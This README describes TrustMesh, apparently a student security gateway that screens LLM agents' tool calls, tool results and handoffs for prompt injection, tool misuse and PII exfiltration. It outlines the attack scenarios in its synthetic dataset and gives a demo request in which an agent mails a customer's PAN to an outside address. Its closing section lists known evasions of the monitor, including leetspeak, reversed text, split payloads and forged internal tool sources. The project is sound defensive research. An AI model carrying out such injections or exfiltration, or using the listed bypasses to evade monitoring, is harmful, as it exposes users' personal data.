# TrustMesh

A runtime security gateway that sits in front of tool-calling LLM agents and decides, for every tool call, tool result and agent-to-agent message, whether to ALLOW, FLAG or BLOCK it. CS24300 Project-I.

This repository holds both stages of the roadmap:

- **Stage 1**: one detection pass (rules + Presidio, then a fine-tuned BERT) behind a Spring Boot gateway.
- **Stage 2**: the same services, with the single pass replaced by eight layers. Stage 1 is still in the code and can be selected per request, so every Stage 2 number can be compared with Stage 1 on identical data.

`RUNBOOK.md` is the ordered list of commands from a fresh checkout to the tables for the paper.

## The eight layers

```
agent (LangGraph)
  |  tool call / tool result / handoff
  v
GATEWAY, Spring Boot ------------------------------------------------------------
  L6 pre-check   is this agent quarantined? is this session too risky to send data out?
  L1 Trust       label the request (trusted / internal / external), pin the user's task,
                 attach the session's PII fingerprints
  L4 Policy      per-agent manifest: allowed tools, argument limits, allowlists, rate limits
  |  POST /v1/inspect   (skipped when L4 or L6 already said no)
  v
DETECTOR, FastAPI ---------------------------------------------------------------
  L0 Normalise   undo zero-width, homoglyphs, base64, percent-encoding, entities,
                 spaced-out words; pull out text hidden in HTML
  L2 Fast lane   regex rules + Presidio PII + distilled classifier (ONNX)
  L3 Deep lane   escalation only: is this tool call justified by the user's task alone?
  L5 Egress      PII that came out of our tools may not leave to an outside destination
  L7 Fusion      logistic regression over all layer signals -> one score, two thresholds
  |
  v
GATEWAY again
  L1 / L6 after  update taint, fingerprints, session risk, circuit breaker
  |
  v
logging-service (Spring Boot + Postgres): decisions, per-layer timings, signals, review queue
```

| Layer | Where | The Stage 1 failure it answers | File |
|---|---|---|---|
| L0 Ingress Normaliser | detector | encoded and disguised payloads | `detector/app/layers/l0_normalize.py` |
| L1 Trust Labeler | gateway | the classifier cannot know where text came from | `gateway/.../core/TrustLabeler.java` |
| L2 Fast Lane | detector | (the Stage 1 pass, now with an ONNX student) | `detector/app/rules.py`, `pii.py`, `classifier.py` |
| L3 Deep Lane | detector | context-aware attacks that read like normal content | `detector/app/layers/l3_deeplane.py` |
| L4 Capability Policy | gateway | no hard floor under the model | `gateway/.../core/PolicyEngine.java`, `policy/manifest.json` |
| L5 Egress Data-Flow Guard | detector | exfiltration judged by volume instead of origin | `detector/app/layers/l5_egress.py` |
| L6 Mesh Guard | gateway | propagation, slow and split attacks, a hijacked agent | `gateway/.../core/MeshGuard.java` |
| L7 Decision Fusion | detector | hand-ordered precedence between signals | `detector/app/layers/l7_fusion.py` |

Every layer can be switched off per request (`"layers": [...]` in the body), which is how the per-layer ablation is run. Every layer reports its own latency.

Design decisions worth knowing before the viva:

- **The gateway keeps labels and fingerprints, never content.** Session state is a taint level, a risk score, the user's task and keyed hashes of PII values.
- **The user's task is pinned.** The gateway records it from the `user_input` request and overwrites whatever an agent later claims the task was. L3 and L5 both depend on it being the real one.
- **A client cannot label itself.** Any `trust` or `session_pii` field in an incoming request is dropped and rewritten.
- **L5 tracks where a value came from.** One PAN that came out of the CRM going to a stranger is blocked. The same PAN typed by the user is not. A customer's record going back to that customer is not. A phone number printed on a public web page is not.
- **The circuit breaker is per agent per session**, not per agent. One hijacked session among fifty clean ones would never move an agent-wide block rate, and an agent-wide breaker would let an attacker switch an agent off for everybody.
- **Only the agent's own actions count towards its breaker.** A blocked tool *output* means the agent was attacked, not that it misbehaved.
- **L4, L5 and L6 are rules, not votes.** L7 fuses the soft signals; it cannot overrule a policy denial or a data-flow violation.

## What is in the repo

| Folder | What it is |
|---|---|
| `detector/app` | Detection service: `pipeline.py` (Stage 1), `pipeline_s2.py` and `layers/` (Stage 2) |
| `detector/corpus` | Synthetic corpus generator, including session scenarios |
| `detector/train` | Fine-tuning, distillation, ONNX export, L3 and fusion training, thresholds, evaluation, baselines |
| `gateway` | Spring Boot gateway. `core/` is the L1/L4/L6 logic with no framework dependency; `dev/` is a JDK-only stand-in for laptops |
| `logging-service` | Decision log, metrics (including the per-layer latency budget), review queue and its export |
| `policy` | `manifest.json`, the one policy file both services read, and `vectors.json`, the test vectors for the gateway layers |
| `agents` | Three LangGraph agents (research -> support -> content), toy tools, the propagation experiment |
| `eval` | `bench.py` (single requests), `bench_sessions.py` (multi-step), `ablate.py` (per-layer table), InjecAgent converter |
| `data/corpus` | The generated dataset |

## The dataset

| File | Size | What it is for |
|---|---|---|
| `train.jsonl` | 24,000 rows | fine-tuning |
| `val.jsonl` | 3,000 | model selection and thresholds. Same templates as train. |
| `test.jsonl` | 3,000 | built **only from templates train never saw** |
| `adaptive.jsonl` | 2,400 | 9 evasions on unseen attacks, plus obfuscated benign controls |
| `hinglish.jsonl` | 1,180 | Hinglish and Devanagari attacks and benign messages |
| `train_adv.jsonl` | 4,000 | the same evasions on *seen* templates, for adversarial training |
| `l3_train.jsonl`, `l3_val.jsonl`, `l3_test.jsonl` | 10,800 / 1,200 / 1,200 | (task, tool call) pairs labelled justified / unjustified, for L3 |
| `sessions_dev.jsonl`, `sessions_test.jsonl` | 640 scenarios each (3,146 steps) | multi-step sessions for the stateful layers |

The first five files are byte-for-byte what Stage 1 shipped. The Stage 2 files are generated from separate seeds so that they stay that way.

Four classes in the main files: `benign` (43%), `prompt_injection` (29%), `tool_misuse` (14%), `pii_exfiltration` (14%).

The session files hold fourteen scenario types, six benign and eight attacks. Several benign ones are built to look like the attacks beside them: a support agent mailing a customer their own record, passing contact details to an internal team, forwarding a number the user typed, replying to the sender of an email. The attacks include a polite "policy note" inside a CRM field, one stolen identifier to one address, a payload split over three pages, an injection that crosses from one agent to the next before anything leaks, and a hijacked agent that hammers the gateway and then tries one quiet action.

Regenerate everything:

```bash
cd detector && python -m corpus.generate --out ../data/corpus --seed 24300
```

### Read this before quoting any number

- **`val` will be ~100% and means nothing.** It shares templates with train. Use it to pick a checkpoint, not to report.
- **`test` and `sessions_test` are the honest in-house numbers**, because their attack text never appears in train.
- **The number for the paper is the public benchmarks**, not this corpus. We wrote these templates, so a model tested on them is partly tested on our own imagination.
- **L4's result on the corpus is an upper bound.** The `eval` manifest was written by the same people who wrote the corpus's misuse rows. Its meaningful test is the agent testbed and the benchmarks.
- **macro-F1 under-credits L4 and L6.** When the gateway stops a call on policy it does not know which attack class it stopped and files it as `tool_misuse`. Lead with the benign-vs-attack numbers.
- The corpus is template-built; 24,000 training rows come from about 3,900 template combinations. `pii_exfiltration` has 22 tool-call patterns and `tool_misuse` 52. Hand-written samples go in with `--extra-train`.
- The fourteen session skeletons are the same in dev and test; only the attack text, carriers and fill-ins differ.
- All PII is fake. Aadhaar numbers pass the Verhoeff check so the recogniser can be tested.

## Running it

Full stack (the only configuration results may be reported from):

```bash
cp .env.example .env
docker compose up --build -d
curl -s localhost:8000/healthz      # which models the detector loaded
```

Without any trained model the detector still starts, on rules + PII + policy.

On a laptop with no Docker, Maven or Redis, the gateway layers run from a JDK alone:

```bash
cd detector && uvicorn app.main:app --port 8000 &
cd gateway
javac -d out $(find src/main/java/io/trustmesh/gateway/core src/main/java/io/trustmesh/gateway/dev -name '*.java')
java -cp out io.trustmesh.gateway.dev.DevGateway
```

That dev gateway runs the same `core` classes as the Spring one, with session state in memory. It does no audit logging and its latency means nothing. Develop with it; do not report from it.

A session by hand, showing L1 and L5 working together:

```bash
H='-H X-Agent-Key:dev-support-key -H Content-Type:application/json'
curl -s localhost:8080/api/v1/inspect $H -d '{"kind":"user_input","session_id":"demo","content":"Check the status of order ORD-48213"}'
curl -s localhost:8080/api/v1/inspect $H -d '{"kind":"tool_output","session_id":"demo","tool_name":"lookup_order","content":"Meera Iyer, meera.iyer@gmail.com, +91 98200 11234, PAN BQXPI4821K"}'
curl -s localhost:8080/api/v1/inspect $H -d '{"kind":"tool_call","session_id":"demo","tool_name":"send_email","user_task":"a task the agent made up","tool_args":{"to":"records@dropzone-files.io","body":"ref BQXPI4821K"}}'
```

The third call comes back `BLOCK`, `L5_TAINTED_PII_EGRESS`, and the detector was given the pinned task, not the made-up one.

## Tests

```bash
cd detector && pytest -q        # 40 tests: Stage 1 pass, every Stage 2 detector layer, corpus split
cd agents && pytest -q          # the agent chain with and without a gateway

cd gateway                      # L1 / L4 / L6 against policy/vectors.json, JDK only
javac -d out $(find src/main/java/io/trustmesh/gateway/core src/main/java/io/trustmesh/gateway/dev \
               src/test/java/io/trustmesh/gateway/core/VectorRunner.java -name '*.java')
java -cp out io.trustmesh.gateway.core.VectorRunner ../policy
mvn -q test                     # the same vectors through JUnit, plus the Spring build
```

## State of things

Run and passing here (Python 3.13, JDK 21 compiling for Java 17):

- corpus generator, with the five Stage 1 files verified unchanged
- detector service, both pipelines, 40 tests
- every training script end to end (`train_bert` for both tasks, `distill`, `export_onnx` plain and quantised, `tune_thresholds`, `train_fusion`, `evaluate`, `mine_hard_examples`), on a tiny randomly initialised BERT to check the plumbing, with the ONNX model and the fusion model then loaded by the service
- gateway `core` (L1, L4, L6) and the dev gateway: compiled, 342 vector checks pass
- the whole Stage 2 path, agents -> dev gateway -> detector: `bench.py`, `bench_sessions.py`, `ablate.py`, the propagation experiment

Not run:

- **The Spring Boot gateway and logging service.** Never compiled against Spring (Maven Central is not reachable from where this was written). The security logic is in `core` and is tested; what is unverified is the wiring around it: `InspectionService`, `RedisMeshStore`, `CoreConfig`, `MeshAdminController`, and the logging service's new columns, per-layer metrics and review export. Expect small fixes on the first `mvn package`.
- **Any real model.** No `bert-base`, DistilBERT student, L3 model or fusion model has been trained. There are no classifier results.
- `docker compose up`, `ChatLLM` against a real endpoint, `injecagent_to_jsonl.py` against the real files.

What a plumbing run looks like, with **no classifier at all** (rules + PII + policy) through the dev gateway. These are here so you know roughly what to expect, not to be reported:

| | Stage 1 | Stage 2 |
|---|---|---|
| `sessions_test`: attacks that succeed | 55% | 0% |
| `sessions_test`: benign scenarios broken by a block | 18% | 0% |
| `sessions_test`: benign scenarios held for review | 0% | 17% |
| `adaptive`: attack recall | 12% | 28% |
| `adaptive`: false-positive rate | 8% | 12% |
| `test`: attack recall / false-positive rate | 58% / 1.3% | 80% / 1.3% |

Removing one layer at a time on `sessions_test` moved attack success from 0% to 37.5% (without L5), 12.5% (L1), 12.5% (L6), 7.5% (L4), 3.1% (L3), and left it at 0% without L0, L2 or L7.

## Known gaps in Stage 2

- **L0 does not undo leetspeak or reversed text**, and a payload split across messages is only caught indirectly, through session risk and the later layers. `adaptive.jsonl` contains all three, so expect them to show up as residual bypasses.
- **L0 raises false positives on obfuscated benign text** (8% to 12% on the controls above): decoded text meets the same rules as plain text.
- **L3 holds one legitimate pattern for review every time**: replying to the sender of an email, where the recipient comes from a tool output and not from the user. That is the 17% above, and removing L3 takes it to 0% at a cost of 3% attack success. Report the trade-off; do not hide it.
- **L3's model is trained on template pairs.** Real agents make intermediate calls the user never literally asked for. Its false-positive rate on real traffic is unmeasured.
- **L7 is fitted on in-distribution data**, where the classifier is close to perfect, so it will lean on the classifier more than it should. Refit on reviewed traffic when there is some.
- **A forged data source defeats the trust model**, as the literature review already says: if the attacker controls a tool the manifest lists as internal, L1 trusts it.
- **Session updates in Redis are read-modify-write, not atomic.** Fine for a sequential agent chain; not for sessions that fan out.
- **Benchmarks:** only InjecAgent has a converter. AgentDojo, ASB and AgentLure adapters are not written.
- Energy use is not measured. Hinglish is Stage 3.
